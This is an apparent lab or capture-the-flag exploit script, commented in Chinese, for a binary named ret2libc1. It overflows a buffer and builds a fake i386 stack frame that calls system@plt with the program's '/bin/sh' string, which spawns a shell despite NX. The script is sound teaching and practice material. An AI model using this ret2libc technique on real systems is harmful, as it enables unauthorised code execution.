#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CLS-04 ret2libc1 利用脚本
==========================
NX 开启无法注入代码，但动态链接二进制的 PLT 中已有 system，且程序内含
"/bin/sh"。按 i386 cdecl 调用约定伪造栈帧：

    | system@plt | 占位返回地址(dummy) | "/bin/sh" 地址 |
   ret->system   system 的返回地址(无关)  system 的第 1 参数

所有地址从 ELF 的 plt/数据段动态解析。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent / "common"))
import pwnkit                                        # noqa: E402
from pwn import p32, log                            # noqa: E402

BINARY = str(Path(__file__).resolve().parent / "ret2libc1")


def main() -> int:
    elf = pwnkit.setup(BINARY)
    pwnkit.assert_offset(BINARY, pwnkit.CANONICAL_OFFSET)

    system_plt = elf.plt["system"]
    binsh = next(elf.search(b"/bin/sh\x00"))
    log.info(f"system@plt = {system_plt:#x}")
    log.info(f'"/bin/sh"  = {binsh:#x}')

    payload = b"A" * pwnkit.CANONICAL_OFFSET
    payload += p32(system_plt)      # 返回后 EIP 进入 system
    payload += p32(0xDEADBEEF)      # system 执行完的返回地址（拿 shell 后无意义）
    payload += p32(binsh)           # system 的参数："/bin/sh"

    io = pwnkit.start(BINARY)
    io.recvline()                   # daily_task 的 echo 输出
    io.sendline(payload)

    ok, data = pwnkit.check_shell(io)
    print(data.decode("utf-8", "replace"))
    pwnkit.save_evidence(__file__, f"run_{pwnkit.stamp()}.log",
                         data.decode("utf-8", "replace"))

    if ok:
        log.success("ret2libc1 伪造 system 栈帧成功")
        return 0
    log.failure("ret2libc1 利用失败")
    return 1


if __name__ == "__main__":
    sys.exit(main())
